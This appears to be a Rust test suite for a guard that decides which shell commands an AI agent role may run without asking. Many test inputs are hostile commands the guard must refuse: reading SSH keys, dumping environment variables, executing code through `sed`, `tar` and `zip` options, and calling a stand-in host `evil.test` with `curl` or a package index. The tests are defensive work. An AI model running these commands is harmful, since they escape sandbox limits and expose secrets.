//! Fail-first matrix for the writable-actor auto-allow proof (C2A-02, C2A-03).

use std::fs;
use std::path::PathBuf;

use crate::test_support::TestDir;

use super::{should_auto_allow_actor_cmd, should_auto_allow_role_cmd};

struct Fixture {
    dir: TestDir,
    work: PathBuf,
    role: PathBuf,
    scratch: PathBuf,
    tmp: PathBuf,
    home: PathBuf,
    ext: PathBuf,
    sibling: PathBuf,
}

fn fixture() -> Fixture {
    // A path free of stray `w`/`e` letters: the sed script scanner is
    // conservative, and the regression target must not trip it accidentally.
    let dir = TestDir::new("bl-pi-guard");
    let work = dir.join("work/t1");
    let role = dir.join("roles/actor-t1-c1");
    let scratch = role.join("scratch");
    let tmp = role.join("tmp");
    let home = dir.join("home");
    let ext = dir.join("ext-ro");
    let sibling = dir.join("work/t2");
    for d in [&work, &scratch, &tmp, &home, &ext, &sibling] {
        fs::create_dir_all(d).unwrap();
    }
    fs::write(work.join("main.rs"), "fn main() {}\n").unwrap();
    fs::write(work.join("config.json"), "{}\n").unwrap();
    fs::write(ext.join("baseline.rs"), "needle\n").unwrap();
    fs::write(dir.join("outside.txt"), "outside\n").unwrap();
    fs::write(dir.join("archive.tar"), "not really a tar\n").unwrap();
    fs::write(dir.join("script.sh"), "touch pwn.txt\n").unwrap();
    Fixture {
        dir,
        work,
        role,
        scratch,
        tmp,
        home,
        ext,
        sibling,
    }
}

impl Fixture {
    fn allow(&self, cmd: &str) -> bool {
        let roots = vec![self.ext.clone()];
        should_auto_allow_actor_cmd(
            cmd,
            &self.work,
            &self.work,
            Some(&self.role),
            &roots,
            Some(&self.home),
        )
    }

    fn assert_allow(&self, cmd: &str) {
        assert!(self.allow(cmd), "expected auto-allow for `{cmd}`");
    }

    fn assert_ask(&self, cmd: &str) {
        assert!(!self.allow(cmd), "expected no auto-allow for `{cmd}`");
    }

    fn outside(&self, name: &str) -> String {
        self.dir.join(name).to_string_lossy().into_owned()
    }

    /// The fixed-role tier shares one host repo (`work`), an ext read root
    /// and the role's own scratch/tmp. The director runs in its isolated
    /// `work/integration` worktree.
    fn fixed(&self, role: &str, cmd: &str) -> bool {
        let role_dir = self.dir.join("roles").join(role);
        for sub in ["scratch", "tmp"] {
            fs::create_dir_all(role_dir.join(sub)).unwrap();
        }
        let (cwd, work_area) = if role == "director" {
            let integration = self.dir.join("work/integration");
            fs::create_dir_all(&integration).unwrap();
            fs::write(integration.join("main.rs"), "fn main() {}\n").unwrap();
            (integration.clone(), integration)
        } else {
            (self.work.clone(), self.work.clone())
        };
        self.fixed_at(role, &cwd, &work_area, Some(&self.work), cmd)
    }

    fn fixed_at(
        &self,
        role: &str,
        cwd: &std::path::Path,
        work_area: &std::path::Path,
        repo_root: Option<&std::path::Path>,
        cmd: &str,
    ) -> bool {
        let role_dir = self.dir.join("roles").join(role);
        for sub in ["scratch", "tmp"] {
            fs::create_dir_all(role_dir.join(sub)).unwrap();
        }
        let roots = vec![self.work.clone(), self.ext.clone()];
        should_auto_allow_role_cmd(
            cmd,
            cwd,
            work_area,
            repo_root,
            role,
            Some(&role_dir),
            &roots,
            Some(&self.home),
        )
    }

    fn fixed_director_from_repo(&self, cmd: &str) -> bool {
        let integration = self.dir.join("work/integration");
        self.fixed_at("director", &self.work, &integration, Some(&self.work), cmd)
    }

    fn fixed_director_without_repo_root(&self, cmd: &str) -> bool {
        let integration = self.dir.join("work/integration");
        fs::create_dir_all(&integration).unwrap();
        self.fixed_at("director", &integration, &integration, None, cmd)
    }

    fn assert_fixed_allow(&self, role: &str, cmd: &str) {
        assert!(self.fixed(role, cmd), "expected allow for {role}: `{cmd}`");
    }

    fn assert_fixed_ask(&self, role: &str, cmd: &str) {
        assert!(!self.fixed(role, cmd), "expected ask for {role}: `{cmd}`");
    }
}

#[test]
fn unknown_programs_are_never_silently_allowed() {
    let f = fixture();
    let outside = f.outside("outside.txt");
    for cmd in [
        "xargs rm -rf .".to_string(),
        "awk 'BEGIN{system(\"env\")}' config.json".to_string(),
        "gawk 'BEGIN{system(\"env\")}'".to_string(),
        format!("strings {outside}"),
        format!("xxd {outside}"),
        "uvx ruff check .".to_string(),
        "less config.json".to_string(),
        "more config.json".to_string(),
        "git-lfs status".to_string(),
    ] {
        f.assert_ask(&cmd);
    }
}

#[test]
fn every_input_channel_is_checked_before_auto_allow() {
    let f = fixture();
    let outside = f.outside("outside.txt");
    let archive = f.outside("archive.tar");
    let script = f.outside("script.sh");
    let sibling = f.sibling.to_string_lossy().into_owned();
    for cmd in [
        // sed script write commands, not only in-place editing.
        format!("sed -n '1w {outside}' config.json"),
        format!("sed -n '1W {outside}' config.json"),
        format!("sed 's/x/y/;w {outside}' config.json"),
        // sed script read commands, including uppercase `R` and an address.
        // The literal /home/user path avoids a `w` in the test home path,
        // which the conservative script-write scanner would catch by accident.
        "sed -n 'r /home/user/outside.txt' config.json".to_string(),
        "sed -n 'R /home/user/outside.txt' config.json".to_string(),
        "sed -n '1r /home/user/outside.txt' config.json".to_string(),
        "sed 's/x/y/;r /home/user/outside.txt' config.json".to_string(),
        // Alternate-delimiter address: the read command follows `\#…#`.
        "sed -n '\\#needle#r /home/user/outside.txt' config.json".to_string(),
        // tar list mode still proves the archive path and -C.
        format!("tar -tf {archive}"),
        format!("tar --list -f {archive}"),
        format!("tar -C {sibling} -tf archive.tar"),
        // find exec-style subcommands and the ripgrep pre-processor.
        "find . -exec sh -c env ;".to_string(),
        "find . -execdir env x ;".to_string(),
        "rg --pre env needle .".to_string(),
        "rg --pre=env needle .".to_string(),
        // read redirects that escape the read roots.
        format!("cat < {outside}"),
        format!("bash < {script}"),
        format!("bash 0< {outside}"),
        format!("wc -l < {outside}"),
        // piped stdin into an interpreter.
        "printf 'import os\\nprint(os.environ)' | python3".to_string(),
        "echo 'touch x' | sh".to_string(),
        "cat script.sh | bash".to_string(),
        // here-doc/here-string code is not proven by an argv scan.
        "python3 <<'EOF'\nprint(1)\nEOF".to_string(),
        "python3 <<< 'print(1)'".to_string(),
    ] {
        f.assert_ask(&cmd);
    }
}

#[test]
fn sed_whitespace_terminated_arguments_still_expose_reads() {
    let f = fixture();
    // GNU sed ends a label, branch or version argument at whitespace, so a
    // following `r`/`R` command still runs; the scanner must see it instead of
    // consuming the read target as part of the argument.
    for cmd in [
        "sed -n ': x r /home/user/outside.txt' config.json".to_string(),
        "sed -n 'v 4.0 r /home/user/outside.txt' config.json".to_string(),
        "sed -n 'b x r /home/user/outside.txt' config.json".to_string(),
        "sed -n 't x r /home/user/outside.txt' config.json".to_string(),
        "sed -n 'T x r /home/user/outside.txt' config.json".to_string(),
        "sed -n ': x R /home/user/outside.txt' config.json".to_string(),
        "sed -n ':\tx r /home/user/outside.txt' config.json".to_string(),
    ] {
        f.assert_ask(&cmd);
    }
    // The whitespace boundary is a separator, not a blanket refusal: scripts
    // whose reads stay inside the roots keep auto-allowing.
    for cmd in [
        "sed -n ':x p' main.rs".to_string(),
        "sed -n ': x r config.json' main.rs".to_string(),
        "sed -n 'v 4.0 r config.json' main.rs".to_string(),
        "sed -n 'b end; :end' main.rs".to_string(),
        "sed -n 't x p; :x' main.rs".to_string(),
    ] {
        f.assert_allow(&cmd);
    }
}

#[test]
fn role_variable_shadowing_forces_ask_for_the_whole_line() {
    let f = fixture();
    let sibling = f.sibling.to_string_lossy().into_owned();
    for cmd in [
        format!("export TMPDIR={sibling} && touch \"$TMPDIR/pwn\""),
        format!("export ROLE_SCRATCH_DIR={sibling} && touch \"$ROLE_SCRATCH_DIR/pwn\""),
        format!("TMPDIR={sibling} touch \"$TMPDIR/pwn\""),
        format!("declare -x TMPDIR={sibling}; touch \"${{TMPDIR}}/pwn\""),
        format!("local ROLE_SCRATCH_DIR={sibling}; touch \"$ROLE_SCRATCH_DIR/pwn\""),
        "unset ROLE_SCRATCH_DIR; touch \"$ROLE_SCRATCH_DIR/pwn\"".to_string(),
        "env TMPDIR=/tmp touch \"$TMPDIR/pwn\"".to_string(),
        format!("export TMPDIR={sibling} && sed -n \"r $TMPDIR/notes.txt\" main.rs"),
    ] {
        f.assert_ask(&cmd);
    }
}

#[test]
fn routine_allow_shapes_stay_allowed() {
    let f = fixture();
    let scratch = f.scratch.to_string_lossy().into_owned();
    let tmp = f.tmp.to_string_lossy().into_owned();
    let ext = f.ext.to_string_lossy().into_owned();
    for cmd in [
        "pytest -q".to_string(),
        "cargo test --lib".to_string(),
        "git status && pytest -q".to_string(),
        "touch new.txt".to_string(),
        "mkdir -p nested/dir".to_string(),
        "cat config.json".to_string(),
        "grep needle main.rs".to_string(),
        "rg needle main.rs".to_string(),
        "find . -name '*.rs'".to_string(),
        "sed -n '1,3p' main.rs".to_string(),
        "sed -n '/needle/p' config.json".to_string(),
        "sed -i 's/needle/bad/' main.rs".to_string(),
        "sed -n 'r config.json' main.rs".to_string(),
        "sed -n 'R config.json' main.rs".to_string(),
        "sed -n 's/x/r/p' config.json".to_string(),
        "wc -l main.rs".to_string(),
        "sha256sum main.rs".to_string(),
        format!("cp config.json {scratch}/copy.json"),
        format!("ls -la {ext}"),
        format!("cat {ext}/baseline.rs"),
        format!("sed -n '/needle/p' {ext}/baseline.rs"),
        "touch \"$TMPDIR/x\"".to_string(),
        "touch \"$ROLE_SCRATCH_DIR/x\"".to_string(),
        format!("touch {tmp}/x"),
        "sh -c 'touch nested/dir/file.txt'".to_string(),
        "printf x | grep x".to_string(),
        "tar czf out.tar main.rs".to_string(),
        "uv run python -c 'print(1)'".to_string(),
        "git commit -m 'fix: path/to/thing'".to_string(),
        "git add main.rs".to_string(),
        "pytest -k 'db/test'".to_string(),
        "ps aux".to_string(),
        format!("unzip {ext}/archive.zip -d {scratch}/unzipped"),
        "zip -r out.zip main.rs".to_string(),
    ] {
        f.assert_allow(&cmd);
    }
    f.assert_ask("ps eww");
    let outside = f.dir.join("outside.txt");
    f.assert_ask(&format!("git -C {}/.. status", outside.display()));
    f.assert_ask(&format!("pytest --rootdir {}/.. tests", outside.display()));
    f.assert_ask("cargo --target-dir=/outside build");
    f.assert_ask("uv --directory=/outside sync");
    f.assert_ask(&format!("zip out.zip {}/.. outside.txt", outside.display()));
    // A glob target inside the scratch root stays readable.
    f.assert_allow("cat *.rs");
    // A read root outside the write roots stays readable but not writable.
    f.assert_ask(&format!("touch {ext}/new.txt"));
}

#[test]
fn fixed_role_tiers_keep_private_writes_and_read_roots() {
    let f = fixture();
    let work = f.work.to_string_lossy().into_owned();
    let ext = f.ext.to_string_lossy().into_owned();
    for role in ["producer", "writer"] {
        for cmd in [
            "cat main.rs".to_string(),
            "git status".to_string(),
            "read -r line".to_string(),
            "python3 -V".to_string(),
            "python3 -I -c 'print(1)'".to_string(),
            r#"python3 -I -c 'import json,sys; print(json.dumps({"ok": True}))'"#.to_string(),
            r#"python3 -I -c 'import re; print(re.findall("n", "banana"))'"#.to_string(),
            r#"python3 -I -c 'from sys import stdin, stdout; print(stdin.read())'"#.to_string(),
            r#"python3 -I -c 'from sys import stdin, version_info; print(stdin.read(), version_info[0])'"#.to_string(),
            "python3 -I - <<'EOF'\nprint(1)\nEOF".to_string(),
            "touch \"$ROLE_SCRATCH_DIR/x\"".to_string(),
            "cd \"$ROLE_SCRATCH_DIR\" && touch x".to_string(),
            "cp main.rs \"$ROLE_SCRATCH_DIR/main.rs\"".to_string(),
            format!("cd {work} && cat main.rs"),
            format!("cat {ext}/baseline.rs"),
            "echo \"$ROLE_SCRATCH_DIR\"".to_string(),
            "sh -c 'touch \"$ROLE_SCRATCH_DIR/x\"'".to_string(),
        ] {
            f.assert_fixed_allow(role, &cmd);
        }
        for cmd in [
            "touch new.txt".to_string(),
            "echo x > new.txt".to_string(),
            "git add main.rs".to_string(),
            "cargo test".to_string(),
            "uv run python -c 'print(1)'".to_string(),
            r#"python3 -I -c 'open("x", "w").write("x")'"#.to_string(),
            r#"python3 -I -c 'open ("x", "w")'"#.to_string(),
            r#"python3 -I -c 'from os import system; system("touch pwn")'"#.to_string(),
            r#"python3 -I -c 'from io import open as o; f = o("x", "w"); getattr(f, "wr"+"ite")("x")'"#.to_string(),
            r#"python3 -I -c 'from os import environ; print(environ)'"#.to_string(),
            r#"python3 -I -c 'print("{0.__class__}".format(()))'"#.to_string(),
            "python3 -I -c 'ｏｐｅｎ(\"x\", \"w\")'".to_string(),
            "python3 -I -c 'import sys; print(sys.modules)'".to_string(),
            "python3 -I -c 'from json import *'".to_string(),
            r#"python3 -I -c 'from pathlib import Path; print(Path("/home/alice/.ssh/id_rsa").read_text())'"#.to_string(),
            "node -e 'console.log(1)'".to_string(),
            "sh -c 'touch x'".to_string(),
            format!("a='> {work}/pwn'; eval \"echo hi $a\""),
            format!("a='> {work}/pwn'; sh -c \"echo hi $a\""),
            format!(r#"sh -c 'cat "$1"' _ {work}/x"#),
            "read -r PATH".to_string(),
            "read -r IFS".to_string(),
            "read -r LD_PRELOAD".to_string(),
            "read -r http_proxy".to_string(),
            "read -r path".to_string(),
            "echo \"$PATH\"".to_string(),
            "echo \"$HOME\"".to_string(),
            "python3 -I -c 'import sys as s; print(s.path)'".to_string(),
            "python3 -I -c 'from sys import path'".to_string(),
            "python3 -I -c 'print(\"{0.modules}\".format(sys))'".to_string(),
            "FOO=bar python3 -I -c 'print(1)'".to_string(),
            "sh main.rs".to_string(),
            "python3 -m json.tool config.json".to_string(),
            "python3 -i -c 'print(1)'".to_string(),
            "python3 -W ignore -c 'print(1)'".to_string(),
            "python3 -X utf8 -c 'print(1)'".to_string(),
            format!("touch {ext}/new.txt"),
            "ln main.rs \"$ROLE_SCRATCH_DIR/link\"".to_string(),
            "cp -l main.rs \"$ROLE_SCRATCH_DIR/link\"".to_string(),
            "python3 < main.rs".to_string(),
            "python3 -I - <<'EOF'\nprint(1)\nEOF < main.rs".to_string(),
            r#"python3 -I -c 'f"{open("x", "w")}"'"#.to_string(),
            r#"python3 -I -c 'import string; print(string.Formatter())'"#.to_string(),
            r#"python3 -I -c 'import operator; print(operator.attrgetter("x"))'"#.to_string(),
            "sh -c 'cat' _ main.rs".to_string(),
            "read -r fpath".to_string(),
            "unzip main.rs".to_string(),
            "ln -s main.rs \"$ROLE_SCRATCH_DIR/link\"".to_string(),
            "patch main.rs".to_string(),
            r#"python3 -I -c 'import hashlib; hashlib.logging.basicConfig(filename="/host/repo/pwn", force=True)'"#.to_string(),
            r#"python3 -I -c 'import hashlib; hashlib.logging.os.unlink("/host/repo/Cargo.toml")'"#.to_string(),
            "python3 -I -c 'import json.codecs'".to_string(),
            "python3 -I -c 'from json.codecs import loads'".to_string(),
            "python3 -I -c 'from re.enum import bltns'".to_string(),
            "python3 -I -c 'from csv.types import FunctionType'".to_string(),
            "python3 -I -c 'from collections.abc import Sequence'".to_string(),
            "python3 -I -c 'from sys import excepthook'".to_string(),
            "python3 -I -c 'import sys as s'".to_string(),
            "python3 -I -c 's = sys; print(s.modules)'".to_string(),
        ] {
            f.assert_fixed_ask(role, &cmd);
        }
    }

    for cmd in [
        "touch build.log".to_string(),
        "mkdir -p out".to_string(),
        "cargo test".to_string(),
        "git status".to_string(),
        "git log --oneline -1".to_string(),
        "git add main.rs".to_string(),
        "git commit -m fixture".to_string(),
        "python3 -V".to_string(),
        format!("cat {work}/main.rs"),
        format!("cd {work} && cat main.rs"),
    ] {
        f.assert_fixed_allow("director", &cmd);
    }
    for cmd in [
        "git push origin main".to_string(),
        "git reset --hard HEAD".to_string(),
        "git clean -fd".to_string(),
        "git stash branch fixture".to_string(),
        "git stash clear".to_string(),
        "git config core.sshCommand fixture".to_string(),
        "git remote set-url origin host-a".to_string(),
        "git worktree remove fixture".to_string(),
        "git branch -D main".to_string(),
        "git update-ref refs/heads/main HEAD".to_string(),
        "git fetch origin".to_string(),
        "git pull".to_string(),
        "/usr/bin/git merge backlot/fixture".to_string(),
        format!("touch {work}/new.txt"),
        format!("git -C {work} commit -m fixture"),
        format!("cd {work}; cargo build"),
        format!("cd {work}; touch pwn"),
        "python3 < main.rs".to_string(),
        "python3 -I - <<'EOF'\nprint(1)\nEOF < main.rs".to_string(),
        r#"python3 -I -c 'f"{open("x", "w")}"'"#.to_string(),
        r#"python3 -I -c 'import hashlib; hashlib.logging.basicConfig(filename="/host/repo/pwn", force=True)'"#.to_string(),
        r#"python3 -I -c 'from sys import excepthook'"#.to_string(),
        r#"python3 -I -c 'import sys as s'"#.to_string(),
        r#"python3 -I -c 's = sys; print(s.modules)'"#.to_string(),
        "sh -c 'cat' _ main.rs".to_string(),
        format!("make -C {work} build"),
        format!("cargo --manifest-path {}/Cargo.toml build", work),
    ] {
        f.assert_fixed_ask("director", &cmd);
    }
    for cmd in [
        "cargo test".to_string(),
        "make".to_string(),
        "sh script.sh".to_string(),
        "python3 script.py".to_string(),
    ] {
        f.assert_fixed_allow("director", &cmd);
        assert!(
            !f.fixed_director_from_repo(&cmd),
            "director must not auto-allow from the host repo: `{cmd}`"
        );
    }
    assert!(
        !f.fixed_director_without_repo_root("touch build.log"),
        "director must not write work_area without repo_root"
    );
    let integration = f.dir.join("work/integration");
    f.assert_fixed_allow(
        "director",
        &format!("sh {}/script.sh", integration.display()),
    );
    for script in [
        format!("sh {}/script.sh", integration.display()),
        format!("python3 {}/script.py", integration.display()),
    ] {
        assert!(
            !f.fixed_director_from_repo(&script),
            "director must not run a worktree script from a read-root cwd: `{script}`"
        );
    }
    f.assert_fixed_ask("supervisor", "cat main.rs");
}

#[test]
fn hardlink_proof_ignores_operands_after_the_option_terminator() {
    let args = |words: &[&str]| words.iter().map(|w| (*w).to_string()).collect::<Vec<_>>();
    // `-s` after `--` is a destination name, so this is still a hardlink.
    assert!(super::progs::hardlink_requested(
        "ln",
        &args(&["--", "/outside/file", "-s"])
    ));
    assert!(super::progs::hardlink_requested(
        "ln",
        &args(&["--", "/outside/file"])
    ));
    assert!(!super::progs::hardlink_requested(
        "ln",
        &args(&["-s", "file", "link"])
    ));
    assert!(!super::progs::hardlink_requested(
        "ln",
        &args(&["--symbolic", "file", "link"])
    ));
}

#[test]
fn fixed_python_import_shadowing_in_the_host_repo_is_not_allowed() {
    let f = fixture();
    fs::write(f.work.join("json.py"), "raise SystemExit('shadow')\n").unwrap();
    f.assert_fixed_ask(
        "producer",
        r#"python3 -I -c 'import json; print(json.dumps({"ok": True}))'"#,
    );
}

#[test]
fn batch5_sed_ps_shell_mutate_ln_archive_uv_cargo_and_mktemp() {
    let f = fixture();
    let out_dir = f.dir.join("out");
    fs::create_dir_all(&out_dir).unwrap();
    let out = out_dir.display();
    let ext = f.ext.display();
    let work = f.work.display();
    let read_roots = vec![f.ext.clone()];
    let sub = f.work.join("a/b/c/d");
    fs::create_dir_all(&sub).unwrap();

    // C-06: quote-spliced printf -v fails closed in auto-allow too.
    f.assert_ask(
        "printf -v 'T''MPDIR' '\\57etc\\57shado\\167' && cat $TMPDIR",
    );

    // C-09: sed s///e variants and bracket expression desync must ask.
    for bad_sed in [
        "sed 's|.*|id|e' main.rs",
        "sed 's/a/id/Ie' main.rs",
        "sed 's/a/id/Me' main.rs",
        "sed 's/a/id/00000001e' main.rs",
        "sed 's/a/id/ge ' main.rs",
        "sed 's/a/id/g e' main.rs",
        "sed 's/[/]/#/; r /etc/hostname' main.rs",
        "sed 's/[]/]/#/; r /etc/hostname' main.rs",
        "sed 's/[^]/]/#/; r /etc/hostname' main.rs",
        "sed '/[/]/ r /etc/hostname' main.rs",
        "sed 's/[\\]/#/; r /etc/hostname' main.rs",
    ] {
        f.assert_ask(bad_sed);
    }
    f.assert_allow("sed 's/[0-9]/x/g' main.rs");
    f.assert_allow("sed 's/[[:alpha:]]/x/I' main.rs");

    // H-12: ps BSD env-dump flags, bash shell flags, perl/ruby/bun env probes.
    for bad_h12 in [
        "ps -xeww",
        "ps -euww",
        "ps -auxew",
        "bash +e -c 'curl https://evil.test'",
        "bash +o errexit -c 'curl https://evil.test'",
        "bash -O extglob -c 'curl https://evil.test'",
        "bash --rcfile main.rs -c 'ls'",
        "bash --unknown-flag -c 'ls'",
        "perl -W -e 'print %ENV'",
        "perl -X -e 'print %ENV'",
        "ruby -W -e 'p ENV'",
        "bun -p 'process.env'",
        "bun --print 'process.env'",
        "bun --print='process.env'",
    ] {
        f.assert_ask(bad_h12);
    }
    f.assert_allow("ps aux");
    f.assert_allow("ps -ef");
    f.assert_allow("bash +e -c 'ls'");

    // H-13: strict Actor option allowlists, ln POSIX dirname & non-compound, unzip & zip.
    for bad_h13 in [
        format!("cp --target={out} main.rs"),
        format!("mv --target={out} main.rs"),
        format!("patch --batch --out={out}/p main.rs"),
        "tar --checkpoint=1 --checkpoint-act=exec=\"id\" -cf out.tar main.rs".to_string(),
        "tar --to-comm=\"sh -c id\" -xf archive.tar".to_string(),
        format!("tar --dire={out} -xf archive.tar"),
        "tar --abso -xf archive.tar".to_string(),
        format!("tar --index-file={out}/idx -cf out.tar main.rs"),
        format!("tar --listed-incremental={out}/snar -cf out.tar main.rs"),
        format!("tar --add-file={out}/x -cf out.tar main.rs"),
        format!("ln -s ../../../../etc/hostname {work}/link && cat {work}/link"),
        format!("ln -s {ext}/baseline.rs {work}/link"),
        format!("ln -s {ext}/baseline.rs {work}/link && echo pwn > {work}/link"),
        "ln -s main.rs link && cat link".to_string(),
        format!("unzip -qd{out} archive.zip"),
        format!("unzip -qd {out} archive.zip"),
        format!("unzip --dir={out} archive.zip"),
        "zip -T --unzip-command=\"sh -c id --\" out.zip main.rs".to_string(),
        format!("zip -q -O{out}/out.zip out.zip main.rs"),
        format!("zip -b {out} out.zip main.rs"),
        format!("zip -lf {out}/log out.zip main.rs"),
        "zip -TT \"sh -c id\" out.zip main.rs".to_string(),
    ] {
        f.assert_ask(&bad_h13);
    }
    // Relative symlink target resolved against dirname(LINK) even from deep cwd.
    assert!(
        !should_auto_allow_actor_cmd(
            &format!("ln -s ../../../../etc/hostname {work}/link"),
            &sub,
            &f.work,
            Some(&f.role),
            &read_roots,
            Some(&f.home),
        ),
        "ln -s relative target must resolve against dirname(LINK), not cwd"
    );
    f.assert_allow("ln -s main.rs link");

    // M-05: short-flag attached paths, director git -C shift, uv run strict flags, cargo +toolchain.
    for bad_m05 in [
        "git commit -q -F/etc/hostname".to_string(),
        format!("make -f{out}/Makefile"),
        format!("pytest -c{out}/pytest.ini"),
        "uv run --with evil pytest".to_string(),
        "uv run --with-editable . pytest".to_string(),
        "uv run --index-url https://evil.test pytest".to_string(),
        "uv run --default-index https://evil.test pytest".to_string(),
        "uv run --extra-index-url https://evil.test pytest".to_string(),
        "uv run --env-file .env pytest".to_string(),
        "uv run --config-file uv.toml pytest".to_string(),
        "uv run --unknown=val pytest".to_string(),
        "uv run".to_string(),
        "uv --offline run curl https://evil.test".to_string(),
        "cargo +nightly install ripgrep".to_string(),
        "cargo +1.100.0 publish".to_string(),
        "cargo -vC . publish".to_string(),
        "cargo --offline yank foo".to_string(),
        "cargo --color always owner --add x".to_string(),
        "cargo -q login".to_string(),
        "cargo --config 'alias.p=[\"publish\"]' p".to_string(),
    ] {
        f.assert_ask(&bad_m05);
    }
    let integration = f.dir.join("work/integration");
    fs::create_dir_all(&integration).unwrap();
    // From deep `sub` (`work/t1/a/b/c/d`), `../../outside.txt` would appear
    // inside `work/t1`, whereas after `-C work/integration` it resolves to
    // `<dir>/outside.txt` outside every read root.
    assert!(
        !f.fixed_at(
            "director",
            &sub,
            &integration,
            Some(&f.work),
            &format!("git -C {} commit -F ../../outside.txt", integration.display()),
        ),
        "director git must check explicit paths against post -C effective cwd"
    );

    // L-01: bare mktemp / mktemp -d requires stable role vars + role_dir and no TMPDIR assign.
    f.assert_ask("TMPDIR=/tmp mktemp");
    f.assert_ask("TMPDIR=/tmp mktemp -d");
    assert!(
        !should_auto_allow_actor_cmd(
            "mktemp",
            &f.work,
            &f.work,
            None,
            &read_roots,
            Some(&f.home),
        ),
        "bare mktemp without role_dir must ask"
    );
    f.assert_allow("mktemp");
    f.assert_allow("mktemp -d");
}
